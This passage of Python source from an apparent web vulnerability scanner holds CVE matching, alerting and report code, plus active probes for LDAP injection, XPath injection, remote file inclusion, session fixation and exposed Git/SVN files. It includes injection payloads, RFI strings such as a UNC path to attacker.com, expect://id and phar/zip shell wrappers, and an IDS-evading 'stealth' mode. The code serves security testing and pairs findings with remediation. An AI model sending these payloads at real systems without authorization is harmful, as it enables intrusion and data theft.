             "affected":"Log4j 2.0-beta9 to 2.14.1","fix":"Upgrade to 2.17.1+"},
            {"cve":"CVE-2021-45046","cvss":"9.0","desc":"Log4Shell bypass via context lookups",
             "affected":"Log4j 2.15.0","fix":"Upgrade to 2.17.1+"},
        ],
        "spring": [
            {"cve":"CVE-2022-22965","cvss":"9.8","desc":"Spring4Shell — RCE via data binding",
             "affected":"Spring Framework <5.3.18, <5.2.20","fix":"Upgrade Spring Framework"},
            {"cve":"CVE-2022-22963","cvss":"9.8","desc":"RCE via SpEL injection in Spring Cloud",
             "affected":"Spring Cloud Function <3.1.7, <3.2.3","fix":"Upgrade Spring Cloud"},
        ],
        "struts": [
            {"cve":"CVE-2017-5638","cvss":"10.0","desc":"RCE via Content-Type header (Equifax breach)",
             "affected":"Struts 2.3.5-2.3.31, 2.5-2.5.10","fix":"Upgrade to 2.5.12+"},
            {"cve":"CVE-2018-11776","cvss":"8.1","desc":"RCE via namespace value",
             "affected":"Struts 2.3-2.5.16","fix":"Upgrade to 2.3.35 / 2.5.17"},
        ],
        "elasticsearch": [
            {"cve":"CVE-2015-1427","cvss":"10.0","desc":"Groovy sandbox escape RCE",
             "affected":"Elasticsearch <1.5.0","fix":"Upgrade or disable dynamic scripting"},
            {"cve":"CVE-2014-3120","cvss":"7.5","desc":"RCE via MVEL dynamic scripting",
             "affected":"Elasticsearch <1.3.8","fix":"Upgrade Elasticsearch"},
        ],
        "redis": [
            {"cve":"CVE-2022-0543","cvss":"10.0","desc":"Lua sandbox escape RCE",
             "affected":"Redis on Debian/Ubuntu systems","fix":"Apply system package update"},
            {"cve":"CVE-2016-10517","cvss":"7.4","desc":"Unauthenticated access to data",
             "affected":"Redis without requirepass","fix":"Set requirepass and bind to localhost"},
        ],
    }

    info("CVE Exploit: Matching detected technologies against CVE database...")
    found = False

    for item in tech_findings:
        if not isinstance(item, dict): continue
        tech_text = (str(item.get("title","")) + " " +
                     str(item.get("detail","")) + " " +
                     str(item.get("description",""))).lower()

        for tech_key, cves in CVE_DB.items():
            if tech_key in tech_text:
                for cve_info in cves:
                    add("cve_exploit", {
                        "type": f"Known CVE — {cve_info['cve']}",
                        "severity": "Critical" if float(cve_info["cvss"]) >= 9.0 else
                                    "High"     if float(cve_info["cvss"]) >= 7.0 else "Medium",
                        "cve": cve_info["cve"],
                        "cvss": cve_info["cvss"],
                        "technology": tech_key,
                        "url": url,
                        "detail": f"{cve_info['cve']} (CVSS {cve_info['cvss']}): {cve_info['desc']} — Affects: {cve_info['affected']}",
                        "remediation": cve_info["fix"],
                    })
                    sev = ("Critical" if float(cve_info["cvss"]) >= 9.0 else
                           "High"     if float(cve_info["cvss"]) >= 7.0 else "Medium")
                    vuln(f"CVE {cve_info['cve']} (CVSS {cve_info['cvss']}) — {tech_key}: {cve_info['desc']}", sev)
                    found = True

    if not found:
        good("CVE Exploit: No known CVE matches for detected technologies")
    _module_done("cve_exploit")


# ═══ ALERT SYSTEM — Telegram + Slack (v13.0) ══════════════════════
def _send_telegram_alert(message):
    """Send critical finding alert to Telegram."""
    bot_token = os.environ.get("TELEGRAM_BOT_TOKEN","").strip()
    chat_id   = os.environ.get("TELEGRAM_CHAT_ID","").strip()
    if not bot_token or not chat_id:
        return
    try:
        tg_url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
        payload = json.dumps({"chat_id": chat_id, "text": message, "parse_mode": "HTML"}).encode()
        req = _ur.Request(tg_url, data=payload,
                          headers={"Content-Type": "application/json"}, method="POST")
        _ur.urlopen(req, timeout=5)
        info("Telegram alert sent ✅")
    except Exception as _e:
        warn(f"Telegram alert failed: {_e}")


def _send_slack_alert(message):
    """Send critical finding alert to Slack."""
    webhook_url = os.environ.get("SLACK_WEBHOOK_URL","").strip()
    if not webhook_url:
        return
    try:
        payload = json.dumps({"text": message}).encode()
        req = _ur.Request(webhook_url, data=payload,
                          headers={"Content-Type": "application/json"}, method="POST")
        _ur.urlopen(req, timeout=5)
        info("Slack alert sent ✅")
    except Exception as _e:
        warn(f"Slack alert failed: {_e}")


def send_critical_alerts(url):
    """Send Telegram/Slack alerts for all Critical findings after scan."""
    tg_token  = os.environ.get("TELEGRAM_BOT_TOKEN","").strip()
    tg_chat   = os.environ.get("TELEGRAM_CHAT_ID","").strip()
    sl_hook   = os.environ.get("SLACK_WEBHOOK_URL","").strip()
    if not any([tg_token, sl_hook]):
        return

    critical_findings = []
    for cat, items in FINDINGS.items():
        _, label = CAT_TITLES.get(cat, ("🔍", cat.upper()))
        for item in (items if isinstance(items, list) else []):
            if isinstance(item, dict) and item.get("severity") == "Critical":
                critical_findings.append((label, item))

    if not critical_findings:
        return

    section("ALERT — CRITICAL FINDINGS NOTIFICATION","🚨")
    counts = _sev_counts()
    summary = (
        f"🚨 <b>WebScan Pro — Critical Alert</b>\n"
        f"🎯 Target: {url}\n"
        f"⏱ Time: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n"
        f"💀 Critical: {counts.get('Critical',0)} | 🔴 High: {counts.get('High',0)} | "
        f"🟡 Medium: {counts.get('Medium',0)}\n\n"
        f"<b>Critical Findings:</b>\n"
    )
    for label, item in critical_findings[:10]:  # max 10
        title = item.get("title") or item.get("type","Finding")
        detail = str(item.get("detail",""))[:100]
        summary += f"⚠ [{label}] {title}\n   {detail}\n"

    if len(critical_findings) > 10:
        summary += f"\n... and {len(critical_findings)-10} more critical findings."

    _send_telegram_alert(summary)
    _send_slack_alert(summary.replace("<b>","*").replace("</b>","*").replace("<br>","\n"))
    good(f"Alerts sent for {len(critical_findings)} critical finding(s)")


# ═══ EXECUTIVE SUMMARY REPORT (v13.0) ════════════════════════════
def _build_executive_report(target, out_path):
    """Build a non-technical Executive Summary report for management/clients."""
    counts = _sev_counts()
    total  = _total()
    score  = _risk_score()
    ts_str = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    # Risk level
    if score >= 80:   risk_label, risk_color, risk_icon = "CRITICAL RISK", "#c0392b", "💀"
    elif score >= 60: risk_label, risk_color, risk_icon = "HIGH RISK",     "#e74c3c", "🔴"
    elif score >= 40: risk_label, risk_color, risk_icon = "MEDIUM RISK",   "#f39c12", "🟡"
    elif score >= 20: risk_label, risk_color, risk_icon = "LOW RISK",      "#27ae60", "🟢"
    else:             risk_label, risk_color, risk_icon = "MINIMAL RISK",  "#2ecc71", "✅"

    # Top critical/high findings for executives
    top_findings = []
    for cat, items in FINDINGS.items():
        meta  = CAT_META.get(cat, {})
        _, label = CAT_TITLES.get(cat, ("🔍", cat.upper()))
        for item in (items if isinstance(items, list) else []):
            if isinstance(item, dict) and item.get("severity") in ("Critical","High"):
                biz_impact = meta.get("biz","")
                top_findings.append({
                    "category": label,
                    "severity": item.get("severity","High"),
                    "title": item.get("title") or item.get("type", cat),
                    "biz_impact": biz_impact,
                    "remediation": item.get("remediation") or item.get("recommendation",""),
                })
    top_findings.sort(key=lambda x: 0 if x["severity"]=="Critical" else 1)

    html = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Executive Security Summary</title>
<style>
  *{{box-sizing:border-box;margin:0;padding:0}}
  body{{font-family:'Segoe UI',Arial,sans-serif;background:#f4f6f9;color:#2c3e50}}
  .cover{{background:linear-gradient(135deg,#1a1a2e 0%,#16213e 50%,#0f3460 100%);
          color:#fff;padding:60px 40px;text-align:center;min-height:200px}}
  .cover h1{{font-size:2.5em;font-weight:300;letter-spacing:2px;margin-bottom:10px}}
  .cover .target{{font-size:1.2em;opacity:.8;margin-bottom:20px;word-break:break-all}}
  .cover .date{{font-size:.9em;opacity:.6}}
  .risk-badge{{display:inline-block;padding:12px 30px;border-radius:30px;
               background:{risk_color};color:#fff;font-size:1.4em;
               font-weight:bold;margin:20px 0;letter-spacing:1px}}
  .container{{max-width:900px;margin:30px auto;padding:0 20px}}
  .card{{background:#fff;border-radius:12px;padding:28px;margin-bottom:24px;
         box-shadow:0 2px 12px rgba(0,0,0,.08)}}
  .card h2{{font-size:1.3em;color:#1a1a2e;border-bottom:2px solid #eee;
             padding-bottom:12px;margin-bottom:18px}}
  .kpi-grid{{display:grid;grid-template-columns:repeat(auto-fit,minmax(140px,1fr));gap:16px}}
  .kpi{{text-align:center;padding:20px 10px;border-radius:10px;color:#fff}}
  .kpi.critical{{background:#c0392b}} .kpi.high{{background:#e74c3c}}
  .kpi.medium{{background:#f39c12}} .kpi.low{{background:#27ae60}}
  .kpi.info{{background:#3498db}} .kpi.total{{background:#2c3e50}}
  .kpi .num{{font-size:2.5em;font-weight:bold;line-height:1}}
  .kpi .lbl{{font-size:.85em;opacity:.9;margin-top:6px;text-transform:uppercase}}
  .finding{{border-left:4px solid #e74c3c;padding:16px;margin-bottom:14px;
             background:#fff8f8;border-radius:0 8px 8px 0}}
  .finding.Critical{{border-color:#c0392b;background:#fff0f0}}
  .finding.High{{border-color:#e74c3c;background:#fff5f5}}
  .finding-title{{font-weight:600;font-size:1em;color:#1a1a2e}}
  .finding-cat{{font-size:.8em;color:#7f8c8d;margin:4px 0}}
  .finding-biz{{font-size:.9em;color:#34495e;margin:8px 0;line-height:1.5}}
  .finding-fix{{font-size:.85em;color:#27ae60;margin-top:8px}}
  .gauge-wrap{{text-align:center;margin:10px 0}}
  .gauge-bar{{height:18px;border-radius:9px;background:#ecf0f1;overflow:hidden;margin:8px 0}}
  .gauge-fill{{height:100%;border-radius:9px;background:{risk_color};
               width:{min(score,100):.0f}%;transition:width .3s}}
  .gauge-score{{font-size:2em;font-weight:bold;color:{risk_color}}}
  .recommendations{{counter-reset:rec}}
  .rec-item{{counter-increment:rec;display:flex;gap:14px;padding:14px;
              margin-bottom:10px;background:#f8f9fa;border-radius:8px}}
  .rec-num{{min-width:32px;height:32px;background:#1a1a2e;color:#fff;
             border-radius:50%;display:flex;align-items:center;justify-content:center;
             font-weight:bold;font-size:.9em;flex-shrink:0}}
  .rec-text{{font-size:.9em;color:#2c3e50;line-height:1.5}}
  .footer{{text-align:center;padding:30px;color:#95a5a6;font-size:.85em}}
  @media print{{body{{background:#fff}}.cover{{-webkit-print-color-adjust:exact}}}}
</style>
</head>
<body>
<div class="cover">
  <h1>⚡ SECURITY ASSESSMENT</h1>
  <div class="target">🎯 {target}</div>
  <div class="date">📅 {ts_str}</div>
  <div class="risk-badge">{risk_icon} {risk_label}</div>
</div>

<div class="container">

  <!-- Risk Score -->
  <div class="card">
    <h2>📊 Overall Risk Score</h2>
    <div class="gauge-wrap">
      <div class="gauge-score">{score:.0f} / 100</div>
      <div class="gauge-bar"><div class="gauge-fill"></div></div>
      <p style="color:#7f8c8d;font-size:.9em">
        {risk_icon} {risk_label} — based on severity-weighted finding analysis
      </p>
    </div>
  </div>

  <!-- KPIs -->
  <div class="card">
    <h2>🔢 Finding Summary</h2>
    <div class="kpi-grid">
      <div class="kpi total"><div class="num">{total}</div><div class="lbl">Total</div></div>
      <div class="kpi critical"><div class="num">{counts.get('Critical',0)}</div><div class="lbl">Critical</div></div>
      <div class="kpi high"><div class="num">{counts.get('High',0)}</div><div class="lbl">High</div></div>
      <div class="kpi medium"><div class="num">{counts.get('Medium',0)}</div><div class="lbl">Medium</div></div>
      <div class="kpi low"><div class="num">{counts.get('Low',0)}</div><div class="lbl">Low</div></div>
      <div class="kpi info"><div class="num">{counts.get('Info',0)}</div><div class="lbl">Info</div></div>
    </div>
  </div>

  <!-- Business Impact -->
  <div class="card">
    <h2>💼 Critical & High Business Impact</h2>
    {"".join(f'''
    <div class="finding {f['severity']}">
      <div class="finding-title">{f['title']}</div>
      <div class="finding-cat">📂 {f['category']} &nbsp;|&nbsp; ⚠ {f['severity']}</div>
      {"<div class='finding-biz'>🏢 <strong>Business Impact:</strong> "+f['biz_impact']+"</div>" if f['biz_impact'] else ""}
      {"<div class='finding-fix'>✅ <strong>Fix:</strong> "+str(f['remediation'])[:200]+"</div>" if f['remediation'] else ""}
    </div>''' for f in top_findings[:15]) or "<p style='color:#7f8c8d'>No Critical or High findings.</p>"}
  </div>

  <!-- Recommendations -->
  <div class="card">
    <h2>✅ Top Recommendations</h2>
    <div class="recommendations">
      {"".join(f'<div class="rec-item"><div class="rec-num">{i+1}</div><div class="rec-text">{r}</div></div>' for i,r in enumerate([
        "Immediately patch all Critical vulnerabilities — these represent active exploitation risk.",
        "Implement a Web Application Firewall (WAF) to block common attack patterns.",
        "Conduct quarterly penetration tests to identify new vulnerabilities before attackers do.",
        "Implement a vulnerability disclosure policy and bug bounty program.",
        "Train development teams on secure coding practices (OWASP Top 10).",
        "Enable multi-factor authentication (MFA) on all administrative interfaces.",
        "Review and restrict all API endpoints — apply rate limiting and authentication.",
        "Encrypt all sensitive data at rest and in transit using TLS 1.2+.",
      ]))}
    </div>
  </div>

</div>
<div class="footer">
  🔒 Generated by WebScan Pro v13.0 &nbsp;|&nbsp; Confidential — For Authorized Recipients Only
</div>
</body>
</html>"""

    with open(out_path, "w", encoding="utf-8") as f:
        f.write(html)
    good(f"Executive Summary saved: {out_path}")


# ═══ SCAN SPEED / MODE CONTROL (v13.0) ════════════════════════════
def _apply_speed_mode(mode):
    """Apply scan speed presets: fast | normal | stealth | thorough."""
    global TIMEOUT, MAX_WORKERS, RATE_LIMIT
    if mode == "fast":
        TIMEOUT     = 4
        MAX_WORKERS = 20
        RATE_LIMIT  = 0.0
        info("Speed: FAST mode — shorter timeouts, more parallelism, no delays")
    elif mode == "stealth":
        TIMEOUT     = 15
        MAX_WORKERS = 2
        RATE_LIMIT  = 2.0
        info("Speed: STEALTH mode — slow, low-noise scan to evade IDS/WAF detection")
    elif mode == "thorough":
        TIMEOUT     = 20
        MAX_WORKERS = 10
        RATE_LIMIT  = 0.3
        info("Speed: THOROUGH mode — deep scan, longer timeouts, full module coverage")
    else:  # normal
        TIMEOUT     = 7
        MAX_WORKERS = 10
        RATE_LIMIT  = 0.0
        info("Speed: NORMAL mode")



# ═══════════════════════════════════════════════════════════════════
# WebScan Pro v14.0 — MODULES 98–127 + PROFESSIONAL FEATURES
# ═══════════════════════════════════════════════════════════════════

# ═══ MODULE 98 — NUCLEI INTEGRATION (v14.0) ════════════════════════
def nuclei_scan(url):
    """MODULE 98 — Nuclei template-based vulnerability scanner."""
    if _module_skip("nuclei"):
        info("Skipping Nuclei scan (already done)"); return
    section("MODULE 98 — NUCLEI INTEGRATION","⚡")
    nuclei_bin = None
    for path in ["/usr/bin/nuclei","/usr/local/bin/nuclei",
                 os.path.expanduser("~/go/bin/nuclei"),"/snap/bin/nuclei"]:
        if os.path.isfile(path):
            nuclei_bin = path; break
    if not nuclei_bin:
        try:
            result = subprocess.run(["which","nuclei"], capture_output=True, text=True, timeout=5)
            if result.returncode == 0:
                nuclei_bin = result.stdout.strip()
        except Exception:
            pass
    if not nuclei_bin:
        warn("Nuclei not installed — install: go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest")
        _module_done("nuclei"); return
    info(f"Nuclei: found at {nuclei_bin}")
    import tempfile as _tf
    out_file = _tf.mktemp(suffix=".json")
    try:
        cmd = [nuclei_bin, "-u", url, "-jsonl", "-o", out_file,
               "-severity", "critical,high,medium",
               "-timeout", "10", "-retries", "1",
               "-silent", "-no-color"]
        info("Nuclei: running scan (may take 2-5 minutes)...")
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
        if os.path.isfile(out_file):
            with open(out_file) as f:
                lines = [l.strip() for l in f if l.strip()]
            count = 0
            for line in lines:
                try:
                    item = json.loads(line)
                    sev = item.get("info",{}).get("severity","info").capitalize()
                    name = item.get("info",{}).get("name","Unknown")
                    tmpl = item.get("template-id","")
                    matched = item.get("matched-at", url)
                    desc = item.get("info",{}).get("description","")
                    refs = item.get("info",{}).get("reference",[])
                    fix  = "; ".join(refs[:2]) if refs else "See Nuclei template for remediation."
                    add("nuclei", {
                        "type": f"Nuclei: {name}",
                        "severity": sev if sev in ("Critical","High","Medium","Low","Info") else "Medium",
                        "template": tmpl,
                        "url": matched,
                        "detail": f"[{tmpl}] {desc[:200]}",
                        "remediation": fix,
                    })
                    vuln(f"Nuclei [{sev}] {name} — {matched}", sev if sev in ("Critical","High","Medium","Low","Info") else "Medium")
                    count += 1
                except Exception:
                    pass
            if count:
                good(f"Nuclei: {count} verified finding(s)")
            else:
                good("Nuclei: No findings")
        else:
            good("Nuclei: Scan complete — no output file (no findings)")
    except subprocess.TimeoutExpired:
        warn("Nuclei: Scan timed out after 10 minutes")
    except Exception as _e:
        warn(f"Nuclei error: {_e}")
    finally:
        if os.path.isfile(out_file):
            try: os.unlink(out_file)
            except Exception: pass
    _module_done("nuclei")


# ═══ MODULE 99 — AUTHENTICATED SCANNING (v14.0) ════════════════════
def authenticated_scan_login(url, login_url=None, username=None, password=None):
    """MODULE 99 — Login and obtain authenticated session for scanning."""
    if _module_skip("auth_scan"):
        info("Skipping Authenticated Scan (already done)"); return
    section("MODULE 99 — AUTHENTICATED SCANNING","🔑")
    if not login_url or not username or not password:
        info("Auth Scan: --login-url, --login-user, --login-pass not provided — skipping")
        _module_done("auth_scan"); return
    info(f"Auth Scan: attempting login at {login_url}")
    try:
        # Step 1: GET login page to get CSRF token
        r = SESSION.get(login_url, timeout=TIMEOUT, verify=False)
        from bs4 import BeautifulSoup as _BS
        soup = _BS(r.text, "html.parser")
        # Find form fields
        form = soup.find("form")
        if not form:
            warn("Auth Scan: No form found on login page"); _module_done("auth_scan"); return
        # Collect all hidden fields (CSRF tokens, etc.)
        post_data = {}
        for inp in form.find_all("input"):
            name  = inp.get("name","")
            value = inp.get("value","")
            if name:
                post_data[name] = value
        # Detect username/password fields
        user_field = pass_field = None
        for inp in form.find_all("input"):
            t = inp.get("type","").lower()
            n = inp.get("name","").lower()
            if t == "password" or "pass" in n:
                pass_field = inp.get("name")
            elif t in ("text","email") or any(x in n for x in ("user","email","login","name")):
                user_field = inp.get("name")
        if not user_field or not pass_field:
            # Fallback: common names
            user_field = user_field or "username"
            pass_field = pass_field or "password"
        post_data[user_field] = username
        post_data[pass_field] = password
        # Step 2: POST login
        action = form.get("action","")
        if action:
            from urllib.parse import urljoin as _uj2
            post_url = _uj2(login_url, action)
        else:
            post_url = login_url
        lr = SESSION.post(post_url, data=post_data, timeout=TIMEOUT,
                          verify=False, allow_redirects=True)
        # Detect success: no login form in response, got cookies
        cookies = dict(SESSION.cookies)
        is_logged_in = False
        if cookies and lr.status_code in (200, 302):
            resp_lower = lr.text.lower()
            fail_signs = ["invalid","incorrect","wrong","failed","error",
                          "try again","login","sign in","password"]
            success_signs = ["logout","sign out","dashboard","profile",
                             "welcome","account","home"]
            if any(s in resp_lower for s in success_signs):
                is_logged_in = True
            elif not any(s in resp_lower for s in fail_signs):
                is_logged_in = True
        if is_logged_in:
            good(f"Auth Scan: Login successful! Session cookies: {list(cookies.keys())}")
            add("auth_scan", {
                "type": "Authenticated Session Established",
                "severity": "Info",
                "url": login_url,
                "detail": f"Successfully logged in as '{username}' — all subsequent scan modules use this session.",
                "cookies": list(cookies.keys()),
                "remediation": "N/A — authenticated scanning enabled",
            })
            info("Auth Scan: All remaining modules will use authenticated session")
        else:
            warn(f"Auth Scan: Login may have failed — check credentials or login form structure")
            add("auth_scan", {
                "type": "Authentication Attempted",
                "severity": "Info",
                "url": login_url,
                "detail": f"Login attempt at {login_url} with user '{username}' — result uncertain",
                "remediation": "N/A",
            })
    except Exception as _e:
        warn(f"Auth Scan error: {_e}")
    _module_done("auth_scan")


# ═══ MODULE 100 — LDAP INJECTION (v14.0) ══════════════════════════
def ldap_injection_scan(url):
    """MODULE 100 — LDAP injection detection."""
    if _module_skip("ldap_inject"):
        info("Skipping LDAP Injection (already done)"); return
    section("MODULE 100 — LDAP INJECTION","📂")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    params = parse_qs(parsed.query)
    found  = False
    payloads = [
        ("*", "LDAP wildcard — returns all entries"),
        ("*)(uid=*", "LDAP filter bypass"),
        ("*)(|(uid=*", "LDAP OR injection"),
        ("admin)(&)", "LDAP AND injection"),
        ("*)(objectClass=*", "objectClass dump"),
        (")(|(cn=*", "CN enumeration"),
        ("\\2a)(uid=*\\2a", "URL-encoded wildcard"),
        ("*)(mail=*", "Email enumeration via LDAP"),
        ("admin)(|(password=*", "Password field injection"),
        ("\\00", "Null byte LDAP injection"),
    ]
    error_signs = ["ldap","invalid dn","filter","objectclass","distinguishedname",
                   "javax.naming","ldap error","search filter","ldap_search",
                   "bind failed","invalid syntax","ldaperror","0x"]
    test_params = list(params.keys())[:3] if params else ["username","user","search","q","login"]
    for pname in test_params:
        for payload, desc in payloads:
            ep = f"{base}{parsed.path}?{pname}={_ue(payload)}"
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
                resp_l = r.text.lower()
                if any(s in resp_l for s in error_signs):
                    add("ldap_inject", {
                        "type": "LDAP Injection",
                        "severity": "High",
                        "url": ep,
                        "param": pname,
                        "payload": payload,
                        "detail": f"LDAP error signature detected with payload '{payload}' on param '{pname}': {desc}",
                        "remediation": (
                            "1. Use parameterized LDAP queries\n"
                            "2. Escape special chars: ( ) * \\ NUL\n"
                            "3. Validate and whitelist all LDAP input\n"
                            "4. Use LDAP SDK's built-in escaping functions"),
                    })
                    vuln(f"LDAP Injection [{pname}={payload}] — {desc}", "High")
                    found = True
                    break
            except Exception:
                pass
    # Also test login endpoints
    for path in ["/login","/auth","/ldap","/directory","/search"]:
        for payload, desc in payloads[:5]:
            try:
                r = SESSION.post(base+path,
                                 data={"username": payload, "password": "test"},
                                 timeout=TIMEOUT, verify=False)
                resp_l = r.text.lower()
                if any(s in resp_l for s in error_signs):
                    add("ldap_inject", {
                        "type": "LDAP Injection via Login",
                        "severity": "Critical",
                        "url": base+path,
                        "payload": payload,
                        "detail": f"LDAP injection in login form at {base+path} with username='{payload}'",
                        "remediation": "Escape all LDAP special characters in authentication filters.",
                    })
                    vuln(f"LDAP Injection in login at {base+path}", "Critical")
                    found = True
                    break
            except Exception:
                pass
    if not found:
        good("LDAP Injection: No injection points found")
    _module_done("ldap_inject")


# ═══ MODULE 101 — XPATH INJECTION (v14.0) ═════════════════════════
def xpath_injection_scan(url):
    """MODULE 101 — XPath injection detection."""
    if _module_skip("xpath_inject"):
        info("Skipping XPath Injection (already done)"); return
    section("MODULE 101 — XPATH INJECTION","📄")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    params = parse_qs(parsed.query)
    found  = False
    payloads = [
        ("' or '1'='1", "Classic XPath OR bypass"),
        ("' or 1=1 or ''='", "XPath tautology"),
        ("x' or name()='username' or 'x'='y", "Node name injection"),
        ("' or count(parent::*[position()=1])=0 or 'a'='b", "XPath count injection"),
        ("1' and '1'='1", "XPath AND injection"),
        ("'] | //user/*[contains(*,'", "XPath union"),
        ("x') or ('1'='1", "Parenthesis bypass"),
        ("' or substring(name(parent::*[position()=1]),1,1)='a", "Blind XPath prefix"),
    ]
    error_signs = ["xpath","xpathexception","javax.xml","xmlexception","xmlparseerror",
                   "unterminated string","invalid expression","xpath error",
                   "org.jdom","xmldocument","xpath syntax"]
    test_params = list(params.keys())[:3] if params else ["id","user","search","q","item"]
    for pname in test_params:
        for payload, desc in payloads:
            ep = f"{base}{parsed.path}?{pname}={_ue(payload)}"
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
                resp_l = r.text.lower()
                if any(s in resp_l for s in error_signs):
                    add("xpath_inject", {
                        "type": "XPath Injection",
                        "severity": "High",
                        "url": ep,
                        "param": pname,
                        "payload": payload,
                        "detail": f"XPath error with payload '{payload}' on '{pname}': {desc}",
                        "remediation": (
                            "1. Use parameterized XPath queries\n"
                            "2. Never concatenate user input into XPath expressions\n"
                            "3. Validate and whitelist all XML query input\n"
                            "4. Use XPath variables instead of string concatenation"),
                    })
                    vuln(f"XPath Injection [{pname}] — {desc}", "High")
                    found = True
                    break
            except Exception:
                pass
    if not found:
        good("XPath Injection: No injection points found")
    _module_done("xpath_inject")


# ═══ MODULE 102 — REMOTE FILE INCLUSION (v14.0) ════════════════════
def rfi_scan(url):
    """MODULE 102 — Remote File Inclusion (RFI) detection."""
    if _module_skip("rfi"):
        info("Skipping RFI (already done)"); return
    section("MODULE 102 — REMOTE FILE INCLUSION","🌐")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    params = parse_qs(parsed.query)
    found  = False
    # RFI test payloads — using safe external URLs
    rfi_payloads = [
        "http://169.254.169.254/",           # AWS IMDS
        "http://metadata.google.internal/",  # GCP metadata
        "http://127.0.0.1/",                 # localhost loopback
        "https://example.com/",              # external domain
        "\\\\attacker.com\\share",           # UNC path (Windows)
        "php://input",                       # PHP wrapper
        "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOyA/Pg==",  # base64 phpinfo
        "expect://id",                       # expect wrapper
        "zip://./shell.zip%23shell",         # zip wrapper
        "phar://./shell.phar/shell",         # phar wrapper
    ]
    rfi_params = list(params.keys()) if params else ["file","page","include","path","doc","load","template","view","url"]
    # Also add common RFI param names
    rfi_params = list(set(rfi_params + ["file","page","include","path","load","template","view","url","module"]))
    success_signs = ["root:","[php","phpinfo","uid=","www-data","content-type: text/html",
                     "<!doctype","<html","apache","nginx"]
    for pname in rfi_params[:6]:
        for payload in rfi_payloads[:5]:
            ep = f"{base}{parsed.path}?{pname}={_ue(payload)}"
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
                resp_l = r.text.lower()
                # RFI confirmed if content of remote URL appears
                if any(s in resp_l for s in success_signs) and r.status_code == 200:
                    add("rfi", {
                        "type": "Remote File Inclusion",
                        "severity": "Critical",
                        "url": ep,
                        "param": pname,
                        "payload": payload,
                        "detail": f"RFI possible — remote content included via param '{pname}'={payload}",
                        "remediation": (
                            "1. Disable allow_url_include in php.ini\n"
                            "2. Never pass user input to include/require functions\n"
                            "3. Use whitelist of allowed files\n"
                            "4. Set open_basedir restriction"),
                    })
                    vuln(f"RFI via param={pname} payload={payload[:40]}", "Critical")
                    found = True
            except Exception:
                pass
    if not found:
        good("RFI: No remote file inclusion found")
    _module_done("rfi")


# ═══ MODULE 103 — SESSION FIXATION (v14.0) ════════════════════════
def session_fixation_scan(url):
    """MODULE 103 — Session Fixation vulnerability detection."""
    if _module_skip("session_fix"):
        info("Skipping Session Fixation (already done)"); return
    section("MODULE 103 — SESSION FIXATION","🍪")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False
    login_paths = ["/login","/signin","/auth","/account/login",
                   "/user/login","/admin/login","/wp-login.php","/api/login"]
    for path in login_paths:
        ep = base + path
        try:
            # Step 1: Set a known session ID before login
            fixed_session = "WEBSCANPRO_TEST_SESSION_12345"
            # Try setting session via cookie
            test_cookies = {"PHPSESSID": fixed_session,
                            "JSESSIONID": fixed_session,
                            "session": fixed_session,
                            "sid": fixed_session}
            r1 = SESSION.get(ep, cookies=test_cookies, timeout=TIMEOUT, verify=False)
            if r1.status_code not in (200, 302, 405):
                continue
            # Check if server accepted our fixed session
            resp_cookies = dict(r1.cookies)
            for ck_name, ck_val in resp_cookies.items():
                if ck_name.upper() in ("PHPSESSID","JSESSIONID","SESSION","SID","SESSIONID"):
                    if ck_val == fixed_session:
                        # Server accepted our fixed session — vulnerable
                        add("session_fix", {
                            "type": "Session Fixation",
                            "severity": "High",
                            "url": ep,
                            "cookie": ck_name,
                            "detail": f"Server accepted pre-set session ID '{fixed_session}' via cookie '{ck_name}' at {ep}. Attacker can fix a session ID and trick user into authenticating with it.",
                            "remediation": (
                                "1. Regenerate session ID on login: session_regenerate_id(true)\n"
                                "2. Reject externally provided session IDs\n"
                                "3. Invalidate old session on login\n"
                                "4. Set HttpOnly and Secure flags on session cookies\n"
                                "5. Use SameSite=Strict cookie attribute"),
                        })
                        vuln(f"Session Fixation at {ep} — cookie '{ck_name}' accepted fixed ID", "High")
                        found = True
                    else:
                        # Server changed session ID — not vulnerable (good behavior)
                        info(f"  Session Fixation: {ep} — server regenerated session (safe)")
            # Also check if session ID is in URL (another fixation vector)
            if "jsessionid=" in r1.url.lower() or "phpsessid=" in r1.url.lower():
                add("session_fix", {
                    "type": "Session ID in URL",
                    "severity": "Medium",
                    "url": r1.url,
                    "detail": f"Session ID exposed in URL — allows session fixation via link sharing",
                    "remediation": "Store session IDs only in cookies, never in URLs.",
                })
                vuln(f"Session ID in URL at {ep}", "Medium")
                found = True
        except Exception:
            pass
    if not found:
        good("Session Fixation: No fixation vulnerability found")
    _module_done("session_fix")


# ═══ MODULE 104 — GIT/SVN EXPOSURE DEEP (v14.0) ════════════════════
def git_svn_exposure_deep(url):
    """MODULE 104 — Deep Git/SVN exposure with source extraction."""
    if _module_skip("git_svn_deep"):
        info("Skipping Git/SVN Deep Exposure (already done)"); return
    section("MODULE 104 — GIT/SVN EXPOSURE (DEEP)","🔀")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False
    # VCS paths to check
    vcs_paths = {
        "git": ["/.git/HEAD","/.git/config","/.git/COMMIT_EDITMSG",
                "/.git/logs/HEAD","/.git/refs/heads/main","/.git/refs/heads/master",
                "/.git/packed-refs","/.git/index","/.git/FETCH_HEAD"],
        "svn": ["/.svn/entries","/.svn/wc.db","/.svn/format","/.svn/README.txt"],
        "hg":  ["/.hg/requires","/.hg/00changelog.i","/.hgignore"],
        "cvs": ["/CVS/Root","/CVS/Repository","/CVS/Entries"],
        "bzr": ["/.bzr/branch-format","/.bzr/repository/format"],
    }
    for vcs, paths in vcs_paths.items():
        for path in paths:
            ep = base + path
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
